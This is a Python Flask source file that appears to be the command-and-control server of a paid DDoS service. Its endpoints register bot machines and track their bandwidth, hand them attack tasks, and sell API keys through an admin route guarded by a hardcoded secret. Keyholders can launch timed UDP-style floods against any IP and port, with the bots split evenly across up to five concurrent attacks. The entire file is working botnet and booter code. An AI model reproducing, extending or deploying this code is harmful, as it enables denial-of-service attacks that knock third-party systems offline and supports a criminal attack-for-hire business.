# api_server.py – Global max concurrent 5, equal bandwidth distribution
from flask import Flask, request, jsonify
from pymongo import MongoClient
from datetime import datetime, timedelta
import threading
import time
import uuid
import os

app = Flask(__name__)

# MongoDB
MONGO_URI = os.getenv("MONGO_URI", "mongodb+srv://...")
client = MongoClient(MONGO_URI)
db = client["ddos_api"]
keys_collection = db["api_keys"]

# Bot tracking
bots = {}
active_attacks = {}  # attack_id -> {target, port, method, end_time, assigned_bots, api_key}
active_attacks_lock = threading.Lock()
GLOBAL_MAX_CONCURRENT = 5  # 🔥 Hard limit – kitne bhi user ho, ek saath sirf 5 attack

@app.route('/api/bot/register', methods=['POST'])
def register_bot():
    data = request.json
    bot_id = data['bot_id']
    bandwidth = data.get('bandwidth', 1000)  # Mbps
    bots[bot_id] = {
        "ip": data['ip'],
        "status": "online",
        "last_seen": time.time(),
        "bandwidth_mbps": bandwidth
    }
    total_gbps = sum(b['bandwidth_mbps'] for b in bots.values()) / 1000
    print(f"[+] Bot {bot_id} added. Total botnet power: {total_gbps:.2f} Gbps")
    return jsonify({"status": "ok"})

@app.route('/api/bot/heartbeat', methods=['POST'])
def heartbeat():
    bot_id = request.json['bot_id']
    if bot_id in bots:
        bots[bot_id]['last_seen'] = time.time()
    return jsonify({"status": "ok"})

@app.route('/api/bot/get_task', methods=['POST'])
def get_task():
    bot_id = request.json['bot_id']
    for attack_id, attack in active_attacks.items():
        if bot_id in attack['assigned_bots']:
            remaining = max(0, int(attack['end_time'] - time.time()))
            if remaining > 0:
                return jsonify({
                    "task": "attack",
                    "attack_id": attack_id,
                    "target": attack['target'],
                    "port": attack['port'],
                    "duration": remaining,
                    "method": attack['method']
                })
            else:
                attack['assigned_bots'].remove(bot_id)
    return jsonify({"task": "idle"})

# ========== ADMIN: GENERATE API KEY (via Telegram/CLI will call this) ==========
@app.route('/api/admin/genkey', methods=['POST'])
def admin_genkey():
    secret = request.json.get('admin_secret')
    if secret != "CHUMT_ADMIN_159357":
        return jsonify({"error": "Unauthorized"}), 401
    
    days = request.json.get('days', 30)
    max_concurrent_per_user = min(request.json.get('max_concurrent', 1), 5)  # per user limit
    
    api_key = str(uuid.uuid4()).replace('-', '')[:24]
    expires_at = datetime.utcnow() + timedelta(days=days)
    keys_collection.insert_one({
        "api_key": api_key,
        "max_concurrent": max_concurrent_per_user,
        "created_at": datetime.utcnow(),
        "expires_at": expires_at,
        "active": True
    })
    return jsonify({
        "api_key": api_key,
        "api_url": f"{request.host_url}api/v1/attack",  # full URL
        "expires_days": days,
        "max_concurrent": max_concurrent_per_user
    })

# ========== MAIN ATTACK API ==========
@app.route('/api/v1/attack', methods=['POST'])
def launch_attack():
    data = request.json
    api_key = data.get('api_key')
    target = data.get('ip')
    port = data.get('port')
    duration = min(data.get('duration', 300), 600)
    method = data.get('method', 'udp')

    # Validate API key
    key_doc = keys_collection.find_one({"api_key": api_key, "active": True})
    if not key_doc or datetime.utcnow() > key_doc['expires_at']:
        return jsonify({"success": False, "error": "Invalid/expired key"}), 401

    per_user_limit = key_doc.get('max_concurrent', 1)
    
    # Global concurrent check
    with active_attacks_lock:
        total_active = len(active_attacks)
        if total_active >= GLOBAL_MAX_CONCURRENT:
            return jsonify({"success": False, "error": f"Global concurrent limit reached ({GLOBAL_MAX_CONCURRENT})"}), 429
        
        # Per-user concurrent check
        user_attacks = sum(1 for a in active_attacks.values() if a.get('api_key') == api_key)
        if user_attacks >= per_user_limit:
            return jsonify({"success": False, "error": f"Your concurrent limit: {per_user_limit}"}), 429

    # Get online bots
    online_bots = [bid for bid, b in bots.items() if b['status'] == 'online' and (time.time() - b['last_seen']) < 60]
    if not online_bots:
        return jsonify({"success": False, "error": "No bots online"}), 503

    # 🔥 EQUAL BANDWIDTH SPLIT – distribute bots evenly among all active attacks (including this new one)
    with active_attacks_lock:
        # Number of attacks after adding this one
        total_attacks_count = len(active_attacks) + 1
        # Total bots available
        total_bots = len(online_bots)
        bots_per_attack = total_bots // total_attacks_count
        if bots_per_attack < 1:
            bots_per_attack = 1
        
        # We need to reassign bots to all attacks to ensure equal distribution
        # Simple approach: reassign all attacks with new splits
        # First, collect all attack IDs and their current bot lists
        all_attacks = list(active_attacks.values())
        # Clear all assignments
        for attack in active_attacks.values():
            attack['assigned_bots'] = []
        
        # Split online_bots into chunks
        bot_list = online_bots.copy()
        for i, attack in enumerate(all_attacks):
            start = i * bots_per_attack
            end = start + bots_per_attack
            if start < len(bot_list):
                attack['assigned_bots'] = bot_list[start:end]
        # Remaining bots go to the new attack (or last)
        remaining = bot_list[total_attacks_count * bots_per_attack:]
        
        # Create new attack
        attack_id = str(uuid.uuid4())[:8]
        end_time = time.time() + duration
        new_attack = {
            "target": target,
            "port": port,
            "duration": duration,
            "method": method,
            "end_time": end_time,
            "assigned_bots": remaining,  # will be reassigned later if needed
            "api_key": api_key,
            "total_packets": 0
        }
        active_attacks[attack_id] = new_attack
        
        # Now reassign all attacks again to make perfect equal split (including new)
        all_attacks = list(active_attacks.values())
        bot_list = online_bots.copy()
        per_attack = len(bot_list) // len(all_attacks)
        for idx, attack in enumerate(all_attacks):
            start = idx * per_attack
            end = start + per_attack
            attack['assigned_bots'] = bot_list[start:end] if start < len(bot_list) else []
        
        # Calculate bandwidth for this attack
        assigned = new_attack['assigned_bots']
        attack_mbps = sum(bots[bid]['bandwidth_mbps'] for bid in assigned)
        attack_gbps = attack_mbps / 1000

        # Cleanup timer
        threading.Timer(duration + 5, lambda: cleanup_attack(attack_id)).start()

    return jsonify({
        "success": True,
        "attack_id": attack_id,
        "target": f"{target}:{port}",
        "duration": duration,
        "method": method,
        "bots_assigned": len(assigned),
        "attack_power_gbps": round(attack_gbps, 2),
        "global_concurrent_used": len(active_attacks),
        "global_concurrent_max": GLOBAL_MAX_CONCURRENT,
        "your_concurrent_max": per_user_limit
    })

def cleanup_attack(attack_id):
    with active_attacks_lock:
        if attack_id in active_attacks:
            del active_attacks[attack_id]

@app.route('/api/v1/status/<attack_id>', methods=['GET'])
def status(attack_id):
    with active_attacks_lock:
        if attack_id not in active_attacks:
            return jsonify({"success": False, "error": "Not found"})
        a = active_attacks[attack_id]
        remaining = max(0, int(a['end_time'] - time.time()))
        return jsonify({
            "success": True,
            "status": "running" if remaining > 0 else "finished",
            "remaining_seconds": remaining,
            "target": f"{a['target']}:{a['port']}",
            "bots_active": len(a['assigned_bots'])
        })

@app.route('/api/v1/bots', methods=['GET'])
def bot_list():
    total_gbps = sum(b['bandwidth_mbps'] for b in bots.values() if b['status'] == 'online') / 1000
    return jsonify({
        "total_bots": len(bots),
        "online_bots": sum(1 for b in bots.values() if b['status'] == 'online'),
        "total_bandwidth_gbps": round(total_gbps, 2),
        "active_attacks": len(active_attacks)
    })

@app.route('/api/v1/health', methods=['GET'])
def health():
    return jsonify({"status": "ok", "version": "3.0", "max_concurrent_global": GLOBAL_MAX_CONCURRENT})

if __name__ == '__main__':
    app.run(host='0.0.0.0', port=5000, threaded=True)